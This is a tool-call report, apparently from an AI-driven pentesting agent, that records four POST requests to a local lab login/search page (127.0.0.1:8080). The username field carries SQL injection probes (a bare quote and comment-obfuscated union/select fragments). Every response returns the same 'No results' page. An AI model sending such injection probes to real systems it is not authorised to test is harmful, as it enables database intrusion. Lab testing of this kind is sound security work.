# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MsGr4kZhTWK0BfvmRLM0BIAplo
- **Identifier**: syntax_error_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form:
    username: '{{params(p)}}'
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 4
method: POST
query: {}
redirect-times: 3
runtime_id: bc64f571-ca6c-47a2-9742-963918c6c74e
timeout: 10
url: http://127.0.0.1:8080/search.php
variables:
    p:
        - x'/**/union/**/select
        - x'/**/union/**/select/**/
        - ''''
        - x'/**/union/**/sel']
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 8,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 48\r\n\r\nusername=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 297,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:34:19 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3648115169.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:34:19 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 9,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 60\r\n\r\nusername=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 309,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:34:19 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1032256002.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:34:19 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 12\r\n\r\nusername=%27",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 261,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:34:19 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3490295177.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:34:19 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 5,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 51\r\n\r\nusername=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fsel%27%5D",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 300,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:34:19 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2094948616.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:34:19 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-4049629945.txt",
  "request_completed_count": 4,
  "request_count": 4,
  "request_sent_count": 4,
  "response_received_count": 4,
  "status_code_distribution": {
    "200": 4
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 4 requests, concurrent=1 ===
[info] [1/4] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=8ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/4] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/4] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/4] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=5ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-4049629945.txt
[info] === Batch Request Summary ===
Total: 4, Sent: 4, Responses: 4, Filtered: 0, Transport errors: 0
Status distribution: map[200:4]

--- Request #1 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 8ms
request #1 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 48

username=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3648115169.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:34:19 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #2 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 9ms
request #2 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 60

username=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1032256002.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:34:19 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #3 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 6ms
request #3 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 12

username=%27
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3490295177.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:34:19 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #4 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 5ms
request #4 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 51

username=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fsel%27%5D
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2094948616.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:34:19 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /search.php | 200 | 372 | 8ms | 
2 | /search.php | 200 | 372 | 9ms | 
3 | /search.php | 200 | 372 | 6ms | 
4 | /search.php | 200 | 372 | 5ms | 

[info] multi-packet summary: requests=4, sent=4, responses=4, filtered=0, errors=0, status=map[200:4]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/16_do_http_request_syntax_error_probe/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/16_do_http_request_syntax_error_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/16_do_http_request_syntax_error_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/16_do_http_request_syntax_error_probe/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/16_do_http_request_syntax_error_probe/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/16_do_http_request_syntax_error_probe/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/91_session_20261201_bc64f/task_react-http1270018080can_you_login_in-3MsGQ50D/tool_calls/16_do_http_request_syntax_error_probe/manifest.json)
